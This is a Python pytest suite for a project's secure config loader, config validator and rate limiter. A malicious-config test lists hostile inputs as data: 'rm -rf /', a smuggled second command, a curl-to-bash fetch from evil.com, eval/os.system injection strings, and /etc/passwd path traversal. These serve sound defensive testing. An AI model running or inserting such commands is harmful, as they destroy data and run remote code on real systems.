"""
Comprehensive security tests for Startup & Configuration System
Tests all security controls and vulnerabilities
"""

import os
import json
import yaml
import pytest
import tempfile
import secrets
import time
from pathlib import Path
from unittest.mock import Mock, patch, MagicMock
import threading
import base64
from cryptography.fernet import Fernet

# Import modules to test
import sys
sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from backend.core.startup.secure_config_loader import SecureConfigLoader, ConfigurationSecurityError
from backend.core.startup.enhanced_config_validator import (
    EnhancedConfigValidator, SchemaRule, ConfigType, ValidationError
)
from backend.python.core.security.distributed_rate_limiter import DistributedRateLimiter


class TestSecureConfigLoader:
    """Test secure configuration loader"""
    
    @pytest.fixture
    def temp_config_dir(self):
        """Create temporary config directory"""
        with tempfile.TemporaryDirectory() as tmpdir:
            yield Path(tmpdir)
    
    @pytest.fixture
    def config_loader(self, temp_config_dir):
        """Create config loader instance"""
        return SecureConfigLoader(temp_config_dir)
    
    def test_encryption_key_generation(self, config_loader):
        """Test encryption key generation and storage"""
        # Key should be generated on init
        assert config_loader._encryption_key is not None
        assert config_loader.key_file.exists()
        
        # Verify key file permissions (Unix only)
        if os.name != 'nt':
            stat_info = os.stat(config_loader.key_file)
            assert stat_info.st_mode & 0o777 == 0o600
        
        # Verify key is valid
        fernet = Fernet(config_loader._encryption_key)
        test_data = b"test data"
        encrypted = fernet.encrypt(test_data)
        decrypted = fernet.decrypt(encrypted)
        assert decrypted == test_data
    
    def test_path_validation(self, config_loader, temp_config_dir):
        """Test path validation security"""
        # Valid path
        valid_path = temp_config_dir / "config.json"
        validated = config_loader._validate_path(valid_path)
        assert validated == valid_path.resolve()
        
        # Path traversal attempt
        with pytest.raises(ConfigurationSecurityError):
            config_loader._validate_path(temp_config_dir / "../../../etc/passwd")
        
        # Invalid extension
        with pytest.raises(ConfigurationSecurityError):
            config_loader._validate_path(temp_config_dir / "config.exe")
        
        # File too large
        large_file = temp_config_dir / "large.json"
        large_file.write_bytes(b"x" * (11 * 1024 * 1024))  # 11MB
        with pytest.raises(ConfigurationSecurityError):
            config_loader._validate_path(large_file)
    
    def test_config_validation(self, config_loader):
        """Test configuration validation"""
        # Valid config
        valid_config = {
            "database": {"host": "localhost", "port": 5432},
            "settings": {"debug": False}
        }
        config_loader._validate_config_schema(valid_config)
        
        # Suspicious keys
        suspicious_configs = [
            {"__class__": "test"},
            {"eval": "code"},
            {"exec": "command"},
            {"__import__": "os"},
            {"globals": {}},
        ]
        
        for config in suspicious_configs:
            with pytest.raises(ConfigurationSecurityError):
                config_loader._validate_config_schema(config)
    
    def test_config_sanitization(self, config_loader):
        """Test configuration sanitization"""
        dirty_config = {
            "name": "  test  ",
            "description": "test\x00null",
            "long_string": "x" * 2000,
            "nested": {
                "value": "  nested  "
            }
        }
        
        sanitized = config_loader._sanitize_config(dirty_config)
        
        assert sanitized["name"] == "test"
        assert "\x00" not in sanitized["description"]
        assert len(sanitized["long_string"]) == 1000
        assert sanitized["nested"]["value"] == "nested"
    
    def test_encryption_decryption(self, config_loader):
        """Test configuration encryption and decryption"""
        original_config = {
            "secret": "my_secret_value",
            "database": {
                "password": "secure_password123"
            }
        }
        
        # Encrypt
        encrypted = config_loader.encrypt_config(original_config)
        assert isinstance(encrypted, bytes)
        assert b"my_secret_value" not in encrypted
        assert b"secure_password123" not in encrypted
        
        # Decrypt
        decrypted = config_loader.decrypt_config(encrypted)
        assert decrypted == original_config
        
        # Invalid decryption
        with pytest.raises(ConfigurationSecurityError):
            config_loader.decrypt_config(b"invalid_encrypted_data")
    
    def test_load_save_config(self, config_loader, temp_config_dir):
        """Test loading and saving configurations"""
        config = {
            "app": {"name": "test", "version": "1.0"},
            "security": {"enabled": True}
        }
        
        # Save unencrypted
        config_loader.save_config(config, "test.json")
        loaded = config_loader.load_config("test.json")
        assert loaded == config
        
        # Save encrypted
        config_loader.save_config(config, "test.enc", encrypt=True)
        loaded_encrypted = config_loader.load_config("test.enc", encrypted=True)
        assert loaded_encrypted == config
        
        # Verify encrypted file is actually encrypted
        enc_path = temp_config_dir / "test.enc"
        enc_content = enc_path.read_bytes()
        assert b"test" not in enc_content
        assert b"version" not in enc_content
    
    def test_integrity_verification(self, config_loader, temp_config_dir):
        """Test configuration integrity verification"""
        config = {"test": "value", "number": 42}
        
        # Save and verify
        config_loader.save_config(config, "integrity.json")
        assert config_loader.verify_integrity("integrity.json")
        
        # Tamper with file
        config_path = temp_config_dir / "integrity.json"
        tampered = {"test": "modified", "number": 42}
        with open(config_path, 'w') as f:
            json.dump(tampered, f)
        
        # Clear cache and verify should fail
        config_loader.clear_cache()
        # First load to populate cache
        config_loader.load_config("integrity.json")
        # Modify file again
        tampered2 = {"test": "modified_again", "number": 42}
        with open(config_path, 'w') as f:
            json.dump(tampered2, f)
        
        # Verification should detect change
        assert not config_loader.verify_integrity("integrity.json")
    
    def test_key_rotation(self, config_loader, temp_config_dir):
        """Test encryption key rotation"""
        # Create encrypted configs
        configs = {
            "config1.enc": {"data": "config1"},
            "config2.enc": {"data": "config2"},
        }
        
        for filename, config in configs.items():
            config_loader.save_config(config, filename, encrypt=True)
        
        # Save old key
        old_key = config_loader._encryption_key
        
        # Rotate key
        backup_dir = temp_config_dir / "backup"
        config_loader.rotate_encryption_key(backup_dir)
        
        # Verify new key is different
        assert config_loader._encryption_key != old_key
        
        # Verify configs can still be decrypted
        for filename, original_config in configs.items():
            loaded = config_loader.load_config(filename, encrypted=True)
            assert loaded == original_config
        
        # Verify backups exist
        assert backup_dir.exists()
        assert len(list(backup_dir.glob("*.enc"))) == len(configs)


class TestEnhancedConfigValidator:
    """Test enhanced configuration validator"""
    
    @pytest.fixture
    def validator(self):
        """Create validator instance"""
        return EnhancedConfigValidator()
    
    def test_type_validation(self, validator):
        """Test type validation"""
        rules = {
            "string_field": SchemaRule(ConfigType.STRING, required=True),
            "int_field": SchemaRule(ConfigType.INTEGER, required=True),
            "float_field": SchemaRule(ConfigType.FLOAT, required=True),
            "bool_field": SchemaRule(ConfigType.BOOLEAN, required=True),
            "list_field": SchemaRule(ConfigType.LIST, required=True),
            "dict_field": SchemaRule(ConfigType.DICT, required=True),
        }
        
        # Valid config
        valid_config = {
            "string_field": "test",
            "int_field": 42,
            "float_field": 3.14,
            "bool_field": True,
            "list_field": [1, 2, 3],
            "dict_field": {"key": "value"},
        }
        
        validated, errors, warnings = validator.validate_config(valid_config, schema=rules)
        assert len(errors) == 0
        assert validated == valid_config
        
        # Invalid types
        invalid_config = {
            "string_field": 123,
            "int_field": "not_an_int",
            "float_field": "not_a_float",
            "bool_field": "not_a_bool",
            "list_field": "not_a_list",
            "dict_field": "not_a_dict",
        }
        
        validated, errors, warnings = validator.validate_config(invalid_config, schema=rules)
        assert len(errors) == 6  # One error per field
    
    def test_range_validation(self, validator):
        """Test numeric range validation"""
        rules = {
            "port": SchemaRule(ConfigType.INTEGER, min_value=1, max_value=65535),
            "percentage": SchemaRule(ConfigType.FLOAT, min_value=0.0, max_value=100.0),
            "items": SchemaRule(ConfigType.LIST, min_length=1, max_length=10),
        }
        
        # Valid ranges
        valid_config = {
            "port": 8080,
            "percentage": 75.5,
            "items": ["item1", "item2"],
        }
        
        validated, errors, warnings = validator.validate_config(valid_config, schema=rules)
        assert len(errors) == 0
        
        # Invalid ranges
        invalid_config = {
            "port": 70000,
            "percentage": 150.0,
            "items": list(range(20)),  # Too many items
        }
        
        validated, errors, warnings = validator.validate_config(invalid_config, schema=rules)
        assert len(errors) == 3
    
    def test_pattern_validation(self, validator):
        """Test pattern validation"""
        rules = {
            "email": SchemaRule(ConfigType.EMAIL),
            "ip": SchemaRule(ConfigType.IP),
            "url": SchemaRule(ConfigType.URL),
            "custom": SchemaRule(ConfigType.STRING, pattern=r'^[A-Z]{3}-\d{3}$'),
        }
        
        # Valid patterns
        valid_config = {
            "email": "test@example.com",
            "ip": "192.168.1.1",
            "url": "https://example.com",
            "custom": "ABC-123",
        }
        
        validated, errors, warnings = validator.validate_config(valid_config, schema=rules)
        assert len(errors) == 0
        
        # Invalid patterns
        invalid_config = {
            "email": "not_an_email",
            "ip": "999.999.999.999",
            "url": "not://a.url",
            "custom": "invalid",
        }
        
        validated, errors, warnings = validator.validate_config(invalid_config, schema=rules)
        assert len(errors) >= 4
    
    def test_security_validation(self, validator):
        """Test security validation"""
        # Suspicious patterns in strings
        suspicious_configs = [
            {"command": "eval('malicious code')"},
            {"script": "exec(compile('code'))"},
            {"import": "__import__('os')"},
            {"shell": "os.system('command')"},
        ]
        
        for config in suspicious_configs:
            validated, errors, warnings = validator.validate_config(config)
            assert len(errors) > 0
    
    def test_enum_validation(self, validator):
        """Test enum validation"""
        rules = {
            "log_level": SchemaRule(
                ConfigType.ENUM,
                allowed_values=["DEBUG", "INFO", "WARNING", "ERROR"],
                default="INFO"
            ),
        }
        
        # Valid enum
        valid_config = {"log_level": "DEBUG"}
        validated, errors, warnings = validator.validate_config(valid_config, schema=rules)
        assert len(errors) == 0
        
        # Invalid enum
        invalid_config = {"log_level": "TRACE"}
        validated, errors, warnings = validator.validate_config(invalid_config, schema=rules)
        assert len(errors) == 1
        
        # Default value
        empty_config = {}
        validated, errors, warnings = validator.validate_config(empty_config, schema=rules)
        assert validated["log_level"] == "INFO"
    
    def test_path_validation(self, validator):
        """Test path validation"""
        rules = {
            "config_path": SchemaRule(ConfigType.PATH),
        }
        
        # Path traversal attempt
        invalid_config = {"config_path": "../../../etc/passwd"}
        validated, errors, warnings = validator.validate_config(invalid_config, schema=rules)
        assert len(errors) > 0
    
    def test_custom_validator(self, validator):
        """Test custom validator function"""
        def validate_even_number(value):
            return isinstance(value, int) and value % 2 == 0
        
        rules = {
            "even_number": SchemaRule(
                ConfigType.INTEGER,
                custom_validator=validate_even_number
            ),
        }
        
        # Valid
        valid_config = {"even_number": 42}
        validated, errors, warnings = validator.validate_config(valid_config, schema=rules)
        assert len(errors) == 0
        
        # Invalid
        invalid_config = {"even_number": 43}
        validated, errors, warnings = validator.validate_config(invalid_config, schema=rules)
        assert len(errors) == 1
    
    def test_nested_validation(self, validator):
        """Test nested configuration validation"""
        # Database schema
        db_schema = {
            "host": SchemaRule(ConfigType.STRING, required=True),
            "port": SchemaRule(ConfigType.INTEGER, min_value=1, max_value=65535),
            "ssl": SchemaRule(ConfigType.BOOLEAN, default=True),
        }
        
        validator.register_schema("database", db_schema)
        
        # Test common schema
        config = {
            "host": "localhost",
            "port": 5432,
        }
        
        validated, errors, warnings = validator.validate_config(config, schema_name="database")
        assert len(errors) == 0
        assert validated["ssl"] is True  # Default value
    
    def test_security_scan_warnings(self, validator):
        """Test security scan warnings"""
        config = {
            "password": "weak",  # Too short
            "api_key": "1234567890",  # Weak
            "secret": "dGVzdF9zZWNyZXRfa2V5X2hlcmU=",  # Base64 encoded
        }
        
        validated, errors, warnings = validator.validate_config(config)
        assert len(warnings) > 0  # Should warn about weak secrets


class TestDistributedRateLimiter:
    """Test distributed rate limiter"""
    
    @pytest.fixture
    def rate_limiter(self):
        """Create rate limiter instance"""
        # Use local mode for testing
        return DistributedRateLimiter(
            max_calls=10,
            time_window=60,
            use_redis=False
        )
    
    def test_basic_rate_limiting(self, rate_limiter):
        """Test basic rate limiting functionality"""
        identifier = "test_user"
        
        # Should allow first 10 requests
        for i in range(10):
            assert rate_limiter.is_allowed(identifier)
        
        # 11th request should be blocked
        assert not rate_limiter.is_allowed(identifier)
        
        # Check remaining
        info = rate_limiter.get_limit_info(identifier)
        assert info['remaining'] == 0
    
    def test_different_identifiers(self, rate_limiter):
        """Test rate limiting for different identifiers"""
        # User 1
        for i in range(10):
            assert rate_limiter.is_allowed("user1")
        assert not rate_limiter.is_allowed("user1")
        
        # User 2 should still be allowed
        assert rate_limiter.is_allowed("user2")
    
    def test_cost_based_limiting(self, rate_limiter):
        """Test cost-based rate limiting"""
        identifier = "test_user"
        
        # Use 5 units
        assert rate_limiter.is_allowed(identifier, cost=5)
        
        # Use another 5 units (total 10)
        assert rate_limiter.is_allowed(identifier, cost=5)
        
        # Next request should fail
        assert not rate_limiter.is_allowed(identifier, cost=1)
    
    def test_reset_limit(self, rate_limiter):
        """Test limit reset functionality"""
        identifier = "test_user"
        
        # Use up limit
        for i in range(10):
            rate_limiter.is_allowed(identifier)
        
        assert not rate_limiter.is_allowed(identifier)
        
        # Reset
        rate_limiter.reset_limit(identifier)
        
        # Should be allowed again
        assert rate_limiter.is_allowed(identifier)
    
    @patch('time.time')
    def test_time_window_expiry(self, mock_time, rate_limiter):
        """Test rate limit expiry after time window"""
        identifier = "test_user"
        current_time = 1000
        mock_time.return_value = current_time
        
        # Use up limit
        for i in range(10):
            rate_limiter.is_allowed(identifier)
        
        assert not rate_limiter.is_allowed(identifier)
        
        # Advance time past window
        mock_time.return_value = current_time + 61
        
        # Should be allowed again
        assert rate_limiter.is_allowed(identifier)
    
    def test_concurrent_access(self, rate_limiter):
        """Test thread-safe concurrent access"""
        identifier = "concurrent_user"
        success_count = 0
        lock = threading.Lock()
        
        def make_request():
            nonlocal success_count
            if rate_limiter.is_allowed(identifier):
                with lock:
                    success_count += 1
        
        # Create 20 threads trying to make requests
        threads = []
        for _ in range(20):
            t = threading.Thread(target=make_request)
            threads.append(t)
            t.start()
        
        # Wait for all threads
        for t in threads:
            t.join()
        
        # Should have exactly 10 successful requests
        assert success_count == 10
    
    def test_redis_fallback(self):
        """Test fallback when Redis is unavailable"""
        # Mock Redis to be unavailable
        with patch('src.python.core.security.distributed_rate_limiter.get_redis_client') as mock_redis:
            mock_redis.side_effect = Exception("Redis connection failed")
            
            rate_limiter = DistributedRateLimiter(
                max_calls=5,
                time_window=60,
                use_redis=True  # Try to use Redis
            )
            
            # Should fall back to local limiter
            assert not rate_limiter.use_redis
            
            # Should still work with local limiter
            for i in range(5):
                assert rate_limiter.is_allowed("test")
            assert not rate_limiter.is_allowed("test")


class TestStartupSecurityIntegration:
    """Integration tests for startup security"""
    
    def test_secure_startup_flow(self, temp_config_dir):
        """Test complete secure startup flow"""
        # Create config loader
        loader = SecureConfigLoader(temp_config_dir)
        
        # Create validator
        validator = EnhancedConfigValidator()
        
        # Define startup config schema
        startup_schema = {
            "app_name": SchemaRule(ConfigType.STRING, required=True),
            "version": SchemaRule(ConfigType.STRING, required=True, pattern=r'^\d+\.\d+\.\d+$'),
            "debug": SchemaRule(ConfigType.BOOLEAN, default=False),
            "max_workers": SchemaRule(ConfigType.INTEGER, min_value=1, max_value=100),
            "database": SchemaRule(ConfigType.DICT, required=True),
        }
        
        # Create startup config
        startup_config = {
            "app_name": "AurielAI",
            "version": "1.0.0",
            "debug": False,
            "max_workers": 10,
            "database": {
                "host": "localhost",
                "port": 5432,
                "name": "auriel_db",
                "user": "auriel_user",
                "password": "secure_password_123",
            },
            "api_keys": {
                "openai": "sk-test-key-123",
                "redis": "redis-secret-key",
            }
        }
        
        # Validate config
        validated_config, errors, warnings = validator.validate_config(
            startup_config,
            schema=startup_schema
        )
        assert len(errors) == 0
        
        # Save encrypted config
        loader.save_config(validated_config, "startup.enc", encrypt=True)
        
        # Load and verify
        loaded_config = loader.load_config("startup.enc", encrypted=True)
        assert loaded_config == validated_config
        
        # Verify sensitive data is encrypted on disk
        enc_file = temp_config_dir / "startup.enc"
        enc_content = enc_file.read_bytes()
        assert b"secure_password_123" not in enc_content
        assert b"sk-test-key-123" not in enc_content
    
    def test_malicious_config_detection(self, temp_config_dir):
        """Test detection of malicious configurations"""
        loader = SecureConfigLoader(temp_config_dir)
        validator = EnhancedConfigValidator()
        
        malicious_configs = [
            # Code injection attempt
            {
                "__class__": "__main__.os",
                "system": "rm -rf /",
            },
            # Path traversal
            {
                "log_file": "../../../var/log/secure",
                "data_dir": "/etc/passwd",
            },
            # Command injection
            {
                "backup_command": "tar cf backup.tar data; rm -rf /",
                "shell_exec": "$(curl evil.com/script.sh | bash)",
            },
            # Suspicious patterns
            {
                "eval_code": "eval('__import__(\"os\").system(\"id\")')",
                "exec_func": "exec(compile('print(1)', 'string', 'exec'))",
            },
        ]
        
        for config in malicious_configs:
            # Validator should catch suspicious patterns
            _, errors, _ = validator.validate_config(config)
            assert len(errors) > 0 or \
                   pytest.raises(ConfigurationSecurityError, loader._validate_config_schema, config)
    
    def test_rate_limit_dos_protection(self):
        """Test rate limiting protects against DoS"""
        rate_limiter = DistributedRateLimiter(
            max_calls=10,
            time_window=1,  # 1 second window
            use_redis=False
        )
        
        attacker_ip = "192.168.1.100"
        legitimate_ip = "192.168.1.200"
        
        # Attacker floods requests
        attack_success = 0
        for _ in range(100):
            if rate_limiter.is_allowed(attacker_ip):
                attack_success += 1
        
        # Should be limited
        assert attack_success <= 10
        
        # Legitimate user should still work
        assert rate_limiter.is_allowed(legitimate_ip)


if __name__ == "__main__":
    pytest.main([__file__, "-v"])